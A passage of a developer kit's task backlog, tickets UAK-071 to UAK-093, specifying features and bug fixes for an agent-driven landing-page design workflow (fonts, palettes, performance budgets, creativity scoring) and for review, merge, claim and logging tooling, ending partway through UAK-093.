- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/design_fonts.py, kit/.uak/tests/test_design_fonts.py
- **Acceptance:** every value of the `type` gene has a pool of at least 6 vetted Google Fonts pairs (display + body, with weights), kept in design_fonts.py; Inter, Roboto, Arial and Geist are never a display face, a round assigns one exact pair per variant (TASK.md and genome.json `fonts`): no two variants of a round share a display or body face; bred children keep the parent's pair unless `type` mutated, fonts of past directions in the taste profile (read from the winning page's Google Fonts link) are not reused in a new project's round 1 (`--allow-repeat` lifts it); the profile records the winning pair, design-lint (round folder) warns when a variant's page loads a different pair than its TASK.md assigned, Why (AXIA R3, 2026-11-11): the type gene said "serif display" and all six agents picked the same pair (Fraunces + Geist); the human: "the fonts in all of them are the same now, they need more variety"
- **Tests:** pools_have_six_pairs, round_pairs_all_distinct, child_keeps_parent_pair, past_direction_fonts_not_reused, lint_flags_wrong_pair
- **Verify:** `python3 kit/.uak/tests/test_design_fonts.py`
- **Next step:** a new kit/.uak/bin/lib/design_fonts.py, then `task_text` in design_round.py

## UAK-072 · Rounds keep light and dark in balance; taste cannot drift a round to one ground

- **Type:** feature
- **Priority:** P1
- **Estimate:** 1.5 h
- **Depends on:** UAK-071
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/design_breed.py, kit/.uak/tests/test_design_ground.py
- **Acceptance:** each genome gets a `ground` (light or dark) derived from its color gene (dark media → dark; light paper → light; ink + one accent, brand duo, saturated field → drawn), written into TASK.md, a round of N ≥ 4 has at least ⌈N/3⌉ light and ⌈N/3⌉ dark variants, also bred rounds (a dark parent's child may be flipped to light, recorded in "because") and taste-seeded rounds, the taste profile stores ground as a trait like the others, Why (AXIA R1–R3): dark won 4 of 5 picks and breeding drifted every later round to dark; the human: "the dark ones gained too much ground over the white ones"
- **Tests:** ground_derived_from_color, round_has_third_light_and_dark, bred_round_flips_to_keep_balance, taste_cannot_make_all_dark
- **Verify:** `python3 kit/.uak/tests/test_design_ground.py && python3 kit/.uak/tests/test_design_breed.py`
- **Next step:** after make_genomes in design_round.py and after breed() in design_breed.py

## UAK-073 · An animation performance budget the capture measures

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-070
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/gallery_pick.py, kit/.uak/tests/test_design_perf.py
- **Acceptance:** TASK.md states the budget for three.js stages: low-power context, DPR ≤ 1.5, ≤ ~40k points or ~10k instances (InstancedMesh / one BufferGeometry), render only while visible, hero capped at 30 fps, drop detail when frames run slow; and for SVG/canvas/CSS stages: animate transforms and opacity, not layout, the capture measures, per viewport, the average frame interval over 3 s (requestAnimationFrame), long tasks and JS heap, writes them to the variant's metrics.json, and flags "heavy" over a threshold set in PROJECT.md (`Design-Frame-Budget-Ms:`, default 50 for WebGL stages and 20 for the rest, on the machine that captures), `uak design pick` shows the frame time and the heavy flag under each variant, Why (AXIA R3 → colonIA R1, 2026-11-11): the human: "it has to find a way not to spend exaggerated resources on three.js"; measured on the Jetson: an R3 three.js hero ran at 122 ms per frame (~8 fps) against 17 ms for an SVG one, and six three.js pages captured at once saturated the machine
- **Tests:** budget_in_task_for_webgl_stage, frame_time_recorded, heavy_flag_over_threshold, pick_shows_frame_time
- **Verify:** `python3 kit/.uak/tests/test_design_perf.py`
- **Next step:** the capture in design_round.py (port the perf probe of /home/joahan/Proyectos/design-rounds/bin/shoot-patient.js)

## UAK-074 · The brief finds the project's material and story beats the way teams really write them

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1.5 h
- **Depends on:** UAK-072
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/tests/test_design_brief_real.py
- **Acceptance:** PNG/JPG files whose width ≥ 1000 and aspect ≈ 16:9 or 16:10 are classified as product screens (not "3D cut-out"); a PNG with a transparent background is a cut-out; .geojson/.json with coordinates is "real data (map)"; .mp4/.webm is video — and brief.md lists real data, the wow is found in "Wow in one sentence:", a `**Wow:**` cell, or a "**Wow N:**" mark inside the flow table; the ask in an `Ask:` line or the CTA of the live product's index.html; headings in Spanish ("Una línea", "Usuarios", "Flujo de la demo", "Datos citables") count like the English ones, the project's name comes from IDEA.md §0's name line, else the web/index.html <title>, Why (colonIA R1, 2026-11-11): the brief said wow MISSING and ask MISSING although IDEA.md has both, and classified four real product screens as "3D cut-out" while missing the real hex.geojson; the lead fixed brief.md by hand
- **Tests:** screens_vs_cutouts, geojson_is_real_data, wow_inside_flow_table, spanish_headings, name_from_title
- **Verify:** `python3 kit/.uak/tests/test_design_brief_real.py`
- **Next step:** the brief/material readers in kit/.uak/bin/lib/design_round.py
## UAK-075 · The kit ships a default design prior learned from real rounds, so every team starts from it

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-074
- **Paths:** kit/.uak/settings/design-prior.json, kit/.uak/bin/lib/design_prior.py, scripts/design_prior.py, kit/.uak/bin/lib/design_round.py, kit/.uak/tests/test_design_prior.py
- **Acceptance:** `kit/.uak/settings/design-prior.json` is shipped and versioned: per gene value a weight with its evidence (picks/shown across how many distinct projects), only traits — no names, no project names, no hex, no pages, no notes text, `python3 scripts/design_prior.py --from ~/.uak/taste/<human>.json [--from ...]` (maintainers, at release) writes it; a trait enters the prior only when it was picked in at least 2 distinct projects with a weight clearly above or below neutral; stylistic genes (type family, ground/color family, scale) are kept neutral unless 3+ projects agree, so the prior never pushes every team to the same look, `uak design round` draws with: prior (when no personal/team profile, or blended with it), then the personal/team profile on top; `--no-prior` turns it off; the "why" of each gene says "prior", "taste" or "spread", the kit's own round rules (bounds, desktop first, stand-by loop, stage, fonts, ground balance, performance, information density) stay in TASK.md/landing-story for everyone regardless of the prior, the release checklist (CHANGELOG step) regenerates the prior from the maintainers' profiles and records how many rounds/projects it came from, Why (2026-11-12, the human): "I thought this was becoming a default of the kit: these iterations are so that anyone gets the best version on GitHub, not that everyone builds their own model"; today the profile lives only in ~/.uak/taste of one machine
- **Tests:** prior_has_traits_only, needs_two_projects_to_enter, stylistic_genes_stay_neutral, round_uses_prior_without_profile, profile_blends_over_prior, no_prior_flag
- **Verify:** `python3 kit/.uak/tests/test_design_prior.py`
- **Next step:** a new kit/.uak/bin/lib/design_prior.py, then the weights argument of make_genomes in design_round.py

## UAK-076 · A team's taste lives in the project repo and one person has one profile

- **Type:** feature
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-067
- **Paths:** kit/.uak/bin/lib/design_taste.py, kit/.uak/bin/lib/gallery_pick.py, kit/.uak/tests/test_design_taste_team.py
- **Acceptance:** `uak design taste --team` folds the project's rounds into `.uak/design/taste.json` in the repo (committed like the rest of .uak/design), so a team shares one profile across machines; round 1 uses team → personal → prior, in that order, the pick page's name field defaults to UAK_HUMAN / git user.name and suggests existing profile names; a typed name that differs only in case, accents or a known alias (`.uak/design/aliases` or `~/.uak/taste/aliases`) maps to the same profile, `uak design taste --merge A B` merges two profiles of the same person, Why (2026-11-12): the same human ended with two profiles ("joahan" from the colonIA page, "JoahanMorales" from the CLI) and a profile that never leaves one machine
- **Tests:** team_profile_in_repo, order_team_personal_prior, name_variants_map_to_one_profile, merge_two_profiles
- **Verify:** `python3 kit/.uak/tests/test_design_taste_team.py`
- **Next step:** profile path resolution in kit/.uak/bin/lib/design_taste.py

## UAK-077 · Landings breathe: an information-density budget for the hero, stated and measured

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-075, UAK-073
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/skills/landing-story/SKILL.md, kit/.uak/tests/test_design_density.py
- **Acceptance:** TASK.md and landing-story state a hero budget at 1920×1080 and 1280×720: one headline, one sentence, one or two actions, at most 3 secondary elements (a stat, a legend, a badge) besides the stage; at most ~45 words in the fold; the stage carries the story, the text doesn't repeat it; no text block over the stage's focal point, the capture counts, at the fold of each viewport, visible text elements and words (and how many overlap the stage's canvas/SVG), writes them to metrics.json, and flags "dense" over the budget; the pick page shows it, later sections: one idea per section, no section with more than ~4 cards or ~80 words, Why (colonIA R1, 2026-11-12): the human on v1, v5 and v6: "too much information, things pop up everywhere and it looks saturated, it's too much for anyone"; on v5 "the pink text doesn't let you see the background"
- **Tests:** budget_in_task_and_skill, capture_counts_words_and_elements, dense_flag_over_budget, overlap_with_stage_counted
- **Verify:** `python3 kit/.uak/tests/test_design_density.py`
- **Next step:** task_text in design_round.py and section 2 of landing-story

## UAK-078 · Color is a palette with roles and proportions, measured from the page, and that is what taste learns

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-077
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/design_color.py, kit/.uak/bin/lib/design_taste.py, kit/.uak/tests/test_design_color.py
- **Acceptance:** each variant gets a palette with roles built from the project's brand colors (brief.md): ground, ink, primary, accent(s), with target area shares (e.g. 60/30/10 or a stated alternative per strategy) and a maximum share for any saturated color; strategies replace the bare labels (monochrome + one accent, brand duo, full brand range, tinted neutrals, …) and are written into TASK.md with the exact hex per role, contrast: ink on ground ≥ 7:1, primary text/buttons ≥ 4.5:1 (checked from the hex, before building), the capture measures the real color use at the 1920 fold (share of saturated pixels, share of dark pixels, the 5 dominant colors and their areas, how much of each brand color appears) into metrics.json; the pick page shows a palette strip per variant, the taste profile learns from the measured features (saturation share, dark share, brand-color coverage, number of hues), not only from the gene label, so "uses color well" is learned as numbers, Why (2026-11-12, the human: "the taste profile uses colors very badly"): measured at the fold, all six AXIA R3 pages were 1–3 % saturated (an almost monochrome navy; the Kavak blue barely appears) while their label said "ink + one accent" or "dark media"; colonIA v4 used a washed pink ("doesn't use the colors well"); the profile learned the labels, not what was on screen
- **Tests:** palette_roles_from_brand_colors, contrast_checked, capture_measures_color_use, taste_learns_measured_color, pick_shows_palette_strip
- **Verify:** `python3 kit/.uak/tests/test_design_color.py`
- **Next step:** a new kit/.uak/bin/lib/design_color.py (roles, contrast, measuring a PNG with the stdlib zlib PNG reader), then task_text

## UAK-079 · test_v59 "a Verify that does not parse is refused" stops flaking under parallel load

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_v59.py, kit/.uak/bin/lib/lint.sh, kit/.uak/bin/lib/plan.sh
- **Acceptance:** find why, under load, `uak lint` reads the old Verify of a task the test just pushed (the failure shows `LINT_OK` plus the negated-rg warning instead of the refusal): a stale claims cache, a fetch that returns before the push is visible, or the test reading too early; fix the cause (not a sleep), the test passes 30 times in a row under `smoke --jobs 4` and alone; a regression case reproduces the race deterministically (e.g. a forced stale cache), Why (v6.1.1 → v6.3, 2026-11-11/12): it failed in 2 of 4 parallel runs during UAK-054 and again in the full smoke before merging UAK-068, each time passing alone; flaky gates train people to rerun instead of read
- **Tests:** a_verify_that_does_not_parse_is_refused, stale_claims_cache_still_refuses
- **Verify:** `python3 kit/.uak/tests/test_v59.py`
- **Next step:** reproduce with `for i in $(seq 30); do UAK_SMOKE_TESTS="test_v59 test_hack test_v58 test_v42" bash kit/.uak/bin/smoke --package-only --jobs 4 || break; done`
## UAK-080 · Breeding from near-identical picks explores instead of failing

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1.5 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/design_breed.py, kit/.uak/tests/test_design_breed_twins.py
- **Acceptance:** when the picks share most of their genes (e.g. 8 of 9), `design round --from` still produces N children: the relaxation ladder's last step treats children of near-identical picks as kin for the shared-genes rule (they only must not be identical), and the round adds wildcards so at least ⌈N/3⌉ children differ from every pick in 4+ genes; every relaxation is recorded in "because", the ground balance (UAK-072) and distinct fonts for wildcards still hold, the human sees why: the cost/mix line says "picks nearly identical (8/9 genes): exploring with N wildcards", Why (AXIA R3, 2026-11-13): the human picked v5 and v3 (both dark, serif, 8 of 9 genes shared); `design round --from R3` failed on every seed with "could not breed … diversity rule", before and after UAK-072 — exactly when the human most needs the kit to explore
- **Tests:** twins_still_breed, twins_round_has_explorers, ground_and_fonts_hold_for_twins, because_explains_twins
- **Verify:** `python3 kit/.uak/tests/test_design_breed_twins.py && python3 kit/.uak/tests/test_design_breed.py`
- **Next step:** the relaxation ladder in kit/.uak/bin/lib/design_breed.py (after the rejected-values steps)
## UAK-081 · The capture catches distorted images (aspect ratio), the "stretched" look the human saw

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** UAK-073
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/tests/test_design_aspect.py
- **Acceptance:** the capture's QA flags "distorted image: file, natural W×H → drawn W×H" when an <img>, <video>, CSS background (size set in both axes) or <canvas> is drawn with an aspect ratio more than 8 % off its natural one and object-fit (or background-size) does not preserve it (fill / explicit stretched sizes), TASK.md and landing-story say: raster images keep their aspect ratio — `object-fit: cover` (crop) or `contain` (fit), never `fill` or a width and height that disagree with the file, Why (AXIA R1, found by the UAK-073 review, 2026-11-13): the human called the images "stretched and ugly"; they were not upscaled but squashed: R1/v2 drew loop.png (900×620) at 532×620 (ratio 0.86 vs 1.45) and resultados-60.png (900×520) at 612×520 with object-fit: fill; no check caught it
- **Tests:** squashed_img_flagged, cover_and_contain_not_flagged, stretched_background_flagged, rule_in_task_and_skill
- **Verify:** `python3 kit/.uak/tests/test_design_aspect.py`
- **Next step:** QA_JS in kit/.uak/bin/lib/design_round.py (next to the upscaled-raster check)
## UAK-082 · test_tokens_coverage no longer fails on Windows when its temp worktree is still locked at cleanup

- **Type:** bug
- **Priority:** P2
- **Estimate:** 30 min
- **Depends on:** —
- **Paths:** kit/.uak/tests/test_tokens_coverage.py
- **Acceptance:** the test's temporary directory is removed with retries (a short backoff for WinError 32 / 5) and a cleanup that still fails is reported as a warning, never as a test failure; every case's own pass/fail is unchanged, if a process of the test itself (git, a hook) still holds `tk-hooks/worktree-1`, it is waited for or closed before cleanup, and the Why names it, Why (CI 2026-11-14, runs 43561825313 and 43563146571 of v6.3.0): both failed only on Windows with `PermissionError: [WinError 32] … uak-tokens-coverage-*\tk-hooks\worktree-1` raised by `TemporaryDirectory` cleanup after every case passed; a rerun went green each time, so the release needed manual reruns
- **Tests:** cleanup_survives_locked_worktree
- **Verify:** `python3 kit/.uak/tests/test_tokens_coverage.py`
- **Next step:** the `tempfile.TemporaryDirectory(prefix="uak-tokens-coverage-")` block in main() of kit/.uak/tests/test_tokens_coverage.py (line ~151)
## UAK-083 · A bred round keeps the rules of a fresh one: picked palettes, distinct fonts, at most two three.js stages, re-shoot

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-071, UAK-073, UAK-078
- **Paths:** kit/.uak/bin/lib/design_breed.py, kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/design_fonts.py, kit/.uak/tests/test_design_breed_rules.py
- **Acceptance:** `design round --from R<k>` gives every child the palettes of the latest palette round with picks (as a fresh round does, via `design_color.picked_palettes` + `with_ground`), and the color gene agrees with the palette's ground, no two variants of a bred round share a display face: a child keeps its parent's pair only when no sibling has it; otherwise it gets a distinct pair of the same `type` gene (and never a past direction's face), a round (fresh or bred) has at most `Design-Max-WebGL` variants whose stage is three.js (default 2, PROJECT.md); the extra ones move to a light stage (canvas 2D, SVG/CSS, scroll, video) and the genome's `because` says why, `design shoot R<k> [v<i>…] --again` recaptures variants that already have PNGs (today the only way is deleting them); the "already had N" line names the flag, when Playwright for Python is missing and the fallback writes screenshots without a QA report, `design shoot` says how to install it (`pip install playwright && python -m playwright install chromium`) instead of only "not captured", Why (colonIA R2, 2026-11-14): bred from R1, the round had no palettes (the human's picks of P1 were ignored), v1/v3 both Anton and v2/v4 both Fraunces (the human, after AXIA: "las fuentes en todos ya son las mismas"), 4 of 6 stages three.js (the human: "no gastar cantidades exageradas de recursos en el three js"); the lead fixed all three by hand
- **Tests:** bred_round_uses_picked_palettes, bred_round_fonts_distinct, webgl_cap_fresh_and_bred, shoot_again_recaptures, shoot_says_how_to_install_playwright
- **Verify:** `python3 kit/.uak/tests/test_design_breed_rules.py`
- **Next step:** the children loop at the end of `run()` in kit/.uak/bin/lib/design_breed.py (after `design_fonts.inherit`), reusing the palette block of design_round.py:789
## UAK-084 · A creativity index: every variant has its own identity motif and hero composition, and the capture flags siblings that came out the same

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-083
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/bin/lib/design_breed.py, kit/.uak/bin/lib/design_metrics.py, kit/.uak/bin/lib/design_creativity.py, kit/.uak/tests/test_design_creativity.py, kit/.uak/bin/lib/commands.tsv, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_design_breed.py, kit/.uak/tests/test_design_breed_notes.py, kit/.uak/tests/test_design_breed_rules.py, kit/.uak/tests/test_design_round.py
- **Acceptance:** `Design-Creativity` in PROJECT.md (1-5, default 3), overridable with `design round ... --creativity N`, is the round's creativity index; the genome records it and TASK.md says what it asks for (1: refine the parent, 3: same family and a new identity, 5: a new direction), every genome has a `composition` gene, the hero's geometry in measurable terms, drawn from at least 6 archetypes (e.g. poster: the headline is the image, centered, at least 40% of the fold; stage full-bleed with the copy in a bottom band; stage left with the copy right; one object centered as a monument with the copy under it; editorial grid led by one huge number; split copy left with the stage right). No two siblings share one while archetypes remain. In a bred round, at creativity 3 or higher, a child's composition differs from its parent's unless the human's note on the parent praises the layout, every genome has a `motif`, the page's one identity idea, taken from a family that does not depend on the domain (craft or pattern of the place, an everyday object as the hero, a typographic poster, a cartography, documentary photography, an illustrated character). Siblings get distinct families. TASK.md asks for ONE motif carried strongly and for few objects: "identity, not quantity". The builder writes it as `<!-- motif: ... -->` at the top of index.html, and `design shoot` copies it into the genome, in a bred round, a child whose parent got a note praising it ("linda", "bonita", "creativa", "identidad", "me encanta"…) inherits the parent's literal motif: TASK.md quotes it as read from the parent's index.html, and the parent's note about too many objects becomes "keep the motif, cut the objects", after a capture, QA_JS records a composition signature at 1920 (headline rect, stage rect and focal point, normalized; ground luminance; dominant hue of the fold). `design shoot` compares the signatures of the round's captured siblings. Two variants that are too close get the warning `clone of v<j>: same hero composition (headline …, stage …)`, and the round gets a creativity score from 0 to 100 (mean pairwise distance), printed by `design shoot` and `design report`, Why (colonIA R2, 2026-11-14): the six variants bred from R1 all came out the same: headline left, hex map right. R1/v1 was the best ("ESTA SUPER LINDA Y CREATIVA") because of its papel picado, a strong identity whose only problem was too many objects. The child kept the genes but lost the motif, since no gene carried it. The human: "deberías añadir un índice de creatividad y volver a hacer esta ronda, el problema está en que ahora todos son iguales … tenía muy bonitas banderas encima, una identidad muy marcada y linda, donde el único problema era que había demasiados objetos encima"
- **Tests:** creativity_from_project_and_flag, compositions_distinct_across_siblings, bred_child_changes_composition_at_creativity_3, motif_families_distinct, praised_parent_motif_inherited_and_quoted, shoot_reads_motif_comment, clone_warning_on_same_signature, creativity_score_in_report
- **Verify:** `python3 kit/.uak/tests/test_design_creativity.py`
- **Next step:** the new `design_creativity.py` holds the archetypes, the motif families, the signature distance and the score;, `make_genomes` in design_round.py and `run()` in design_breed.py (after `_distinct_display_faces`) assign composition and motif;, QA_JS in design_round.py (near the `focal` rect) records the signature.
## UAK-086 · `design shoot` no longer loses a variant to a 30 s screenshot timeout after the QA pass

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-084
- **Paths:** kit/.uak/bin/lib/design_round.py, kit/.uak/tests/test_design_shoot_timeout.py
- **Acceptance:** the capture takes each viewport's screenshots BEFORE the long QA work (frame timing, background-image loads, mass), or gives `page.screenshot` a timeout that scales with the page height (at least 90 s for a full-page capture at device scale 2), a screenshot that still times out leaves the variant's other viewports and its qa.json written, and the line names the viewport ("390-full timed out after 90 s: the page keeps repainting; pause loops off screen"), never "captured none" for a variant whose 1920 and 1280 were fine, shooting several variants at once (agents shooting in parallel on one machine) is serialized by a lock file in the round folder, so one shoot never starves another, Why (colonIA R3, 2026-11-15): R3/v4 never got a 390.png in 5 runs: `Page.screenshot: Timeout 30000ms exceeded`. Alone and without the QA pass, the same page shot its 390 full page (780x12620) in 3.4 s; after MEDIA_JS + QA_JS the viewport shot took 17 s and the full page 35 s. The lead captured 390 by hand. R3/v3's agent also lost 3 passes with six variants shooting at once (load average ~17)
- **Tests:** screenshots_before_qa, timeout_scales_with_height, timeout_names_viewport_keeps_others, parallel_shoots_serialized
- **Verify:** `python3 kit/.uak/tests/test_design_shoot_timeout.py`
- **Next step:** the `for name, w, h in (("1920", …` loop in the `_PLAYWRIGHT` script of kit/.uak/bin/lib/design_round.py (~line 1197)
## UAK-085 · A bred round keeps a praised parent's motif even when the parent predates motifs, and its TASK.md does not tell the child to keep the parent's layout at creativity 3+

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** UAK-084
- **Paths:** kit/.uak/bin/lib/design_creativity.py, kit/.uak/bin/lib/design_breed.py, kit/.uak/tests/test_design_creativity_inherit.py
- **Acceptance:** a child of a praised parent inherits the parent's motif when the parent's genome has no `motif.family` but its index.html has a `<!-- motif: -->` comment. The family is taken from the parent's genome when present, else it is the first family no sibling uses, and the inherited text is quoted, when the parent has neither, TASK.md tells the child to read the parent's page and name its motif. This already exists as "(its index.html has no motif comment: read the page)", but it was unreachable because `assign` required the family first, at creativity 3 or higher, `child_task` no longer says "keep the rest of the parent's look". It says the other genes are kept, and that the composition and motif above replace the parent's hero layout. At 1-2 the old sentence stays, the creativity line and the inheritance line no longer contradict each other: level 4 says "a clearly different composition; a new motif unless the human praised the parent's", Why (colonIA R3, 2026-11-15): bred from R1 at creativity 4, the child of R1/v1 got the motif family "specimen sheet" instead of R1/v1's papel picado, which the human loved: "tenía muy bonitas banderas encima, una identidad muy marcada". R1's genomes come from before UAK-084, so `assign` saw no `motif.family` and skipped the inheritance. TASK.md also still said "keep the rest of the parent's look", which pulls the child back to the parent's layout, the same convergence that made R2's six heroes identical. The lead added motif comments to R1/v1 and R1/v5 and fixed R3/v1, v2 and v6 by hand
- **Tests:** inherits_motif_text_without_family, no_motif_comment_says_read_the_page, child_task_layout_sentence_by_level, level4_text_mentions_praised_motif
- **Verify:** `python3 kit/.uak/tests/test_design_creativity_inherit.py`
- **Next step:** the `inherit = par and praised(note) and (par.get("motif") or {}).get("family")` line in `assign()` (design_creativity.py:~97);, `child_task` in design_breed.py:326.
## UAK-087 · `review` records a valid verdict when the SHA's existing approval names an identity never seen or retired

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/tests/test_review_unseen_approval.py
- **Acceptance:** with reviews/ID.md approving the current SHA by an identity that has no meta/agents file or is retired, `uak review ID --start` does not answer SKIP and `uak review ID --sha SHA --verdict approve` by a valid reviewer records the verdict; `uak merge` then accepts it, an approval by a seen, not retired identity keeps today's answers ("already approved by X on this SHA"), the replaced approval is named in the output ("replaces an approval by ghost, never seen on claims"), Why (private sprint on v6.4.0, 2026-11-17, agent note): review refused to record because an unknown identity had approved the SHA, and merge rejected that same approval as "never seen on claims or retired": the task could only go to the human. docs/blackbox/harvest-2026-11.md #3
- **Tests:** unseen_approval_does_not_skip_start, valid_reviewer_replaces_unseen_approval, seen_approval_still_skips, merge_accepts_the_replacement
- **Verify:** `python3 kit/.uak/tests/test_review_unseen_approval.py`
- **Next step:** the two "already approved by" branches (~lines 181 and 238) and the "never seen on claims or retired" gate (~line 286) of kit/.uak/bin/lib/review-merge.sh

## UAK-088 · `wt new ID --agent NAME` resumes a claim that already belongs to NAME

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/wt, kit/.uak/bin/lib/claim.sh, kit/.uak/tests/test_wt_resume_claim.py
- **Acceptance:** after `uak handover ID --to NAME` (or a claim NAME made on another machine), `wt new ID --agent NAME` creates the worktree on the task's existing branch with its .uak-env, and says it resumed the claim; it does not answer "already has claims/ID.md", a claim owned by another identity keeps the refusal, and names the owner, the branch is fetched from origin when it only exists there, Why (UpiixSol, 2026-11-13, two agent notes): "wt new refuses owner of a handed-over claim"; "wt new UPS-052 --agent david-5 refused… had to git worktree add by hand". docs/blackbox/harvest-2026-11.md #4
- **Tests:** resumes_own_claim_after_handover, refuses_claim_of_another_identity, fetches_the_remote_branch
- **Verify:** `python3 kit/.uak/tests/test_wt_resume_claim.py`
- **Next step:** the already-claimed check at kit/.uak/bin/lib/claim.sh:19 and the claim call in kit/.uak/bin/wt

## UAK-089 · The black box is published without harness hooks

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/uak, kit/.uak/bin/bb, kit/.uak/tests/test_bb_flush_no_hooks.py
- **Acceptance:** a `uak` command that ends with pending black box lines older than 10 minutes (and no flush in the last 10) starts `bb flush --quiet` in the background, detached, without delaying or changing the command's output or exit code, UAK_BLACKBOX=off starts nothing; a failed flush stays silent and keeps the pending lines, the hook's own flush keeps working and the two never run at once (the `flushed` stamp is taken first), Why (the kit's own repo, 10 → 15 Nov 2026): 61 errors sat in .git/uak-blackbox.pending and none was published, because flush only starts from a harness hook and the kit is driven by subagents and plain shells. docs/blackbox/harvest-2026-11.md #2
- **Tests:** old_pending_is_flushed_by_a_plain_command, fresh_pending_waits, blackbox_off_starts_nothing, output_and_exit_code_unchanged
- **Verify:** `python3 kit/.uak/tests/test_bb_flush_no_hooks.py`
- **Next step:** the flush trigger in kit/.uak/bin/hook:637 (copy its condition) and the calls counter at kit/.uak/bin/uak:104

## UAK-090 · The weekly harvest finds the repos again, and an empty harvest fails

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** scripts/blackbox_harvest.py, .github/workflows/blackbox-harvest.yml, kit/.uak/tests/test_harvest_discovery.py
- **Acceptance:** discovery calls `gh search code` with `--filename PROJECT.md` (text "Plan-Channel") and `--filename BLACKBOX.md`, and drops repos where neither claims:blackbox/ nor .uak/BLACKBOX.md has a kit line, no repo found exits 1 with the gh error when there is one, and the workflow step fails instead of ending green with no issue, the test stubs `gh` (a Python stub on PATH, no sh) and checks the arguments and the parsing, Why (2026-11-20): `gh search code "path:.uak filename:PROJECT.md Mode"` returns nothing; the weekly workflow has been green and has never opened an issue. By hand with --filename the search finds 14 repos. docs/blackbox/harvest-2026-11.md #1
- **Tests:** discovery_uses_filename_flag, repos_without_kit_lines_are_dropped, empty_discovery_exits_1
- **Verify:** `python3 kit/.uak/tests/test_harvest_discovery.py`
- **Next step:** `search()` and the `repos = …` line of scripts/blackbox_harvest.py

## UAK-091 · A guessed spelling gets the right one back: nearest command, `--approve`, a bare SHA

- **Type:** feature
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-089
- **Paths:** kit/.uak/bin/uak, kit/.uak/tests/test_cli_spelling_hints.py
- **Acceptance:** an unknown command names the nearest registered one when there is one ("Unknown command: decisions. Did you mean: decision"; `owners` → the OWNERS.md file; `agents` → `status --agents` or the right command), `review ID --approve` / `--reject` answer with the exact line to run (`--sha SHA --verdict approve`); `review ID SHA`, `status ID SHA` and `merge ID NAME` name the flag the bare word needs, `done ID --pr BRANCH` answers with the PR's URL command (`bash .uak/bin/wt pr`) and says a branch name is not a URL; `log --task ID` says the ID goes first, exit codes and UAK_CODE stay as they are; only the text gains the hint, Why (harvest 2026-11): review with a bare SHA ×4, `--approve` ×2, merge with a name ×2, unknown commands decisions/owners/agents/kit-hashes, `done --pr <branch>` ×2, `log --task`. docs/blackbox/harvest-2026-11.md #5
- **Tests:** unknown_command_suggests_nearest, review_approve_flag_names_verdict, bare_sha_names_the_flag, done_branch_is_not_a_url
- **Verify:** `python3 kit/.uak/tests/test_cli_spelling_hints.py`
- **Next step:** kit/.uak/bin/uak:107 (unknown command) and the argument loop at kit/.uak/bin/uak:247-258

## UAK-092 · `integrate` records a task whose reviewed code is already on main

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-087
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/tests/test_integrate_on_main.py
- **Acceptance:** when the approved SHA is an ancestor of main and the branch has commits after it, `integrate` records the task INTEGRATED at the approved SHA and names the leftover commits ("1 commit after the approved SHA is not on main: <sha> <subject>"), instead of refusing, a CANCELLED task whose PR merge is on main can be recorded by a human (`UAK_HUMAN=NAME uak integrate ID --reason TEXT`), and its dependents can then be claimed, code on main with no approval at all keeps today's refusal for agents (the human record stays the only way), Why (UpiixSol, 11 → 18 Nov 2026): 15 refusals "Missing verifiable approval" and two agent notes: "a task merged on the forge before its claim was cancelled… its dependents now refuse to claim"; "UPS-031 is in main (PR #50) but stays AVAILABLE… integrate blocked by an unmerged review commit". docs/blackbox/harvest-2026-11.md #6
- **Tests:** approved_ancestor_with_leftover_commit_integrates, cancelled_with_merged_pr_recorded_by_human, dependents_claimable_after, unapproved_code_still_refused
- **Verify:** `python3 kit/.uak/tests/test_integrate_on_main.py`
- **Next step:** `integrate` in kit/.uak/bin/lib/review-merge.sh (~line 862, the refusal reasons)

## UAK-093 · A design critique survives commits that touch no UI, and `done` names the fallback when the critic agent is missing

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/done.sh, kit/.uak/skills/product-ui/SKILL.md, kit/.uak/tests/test_critic_stale_ui_only.py
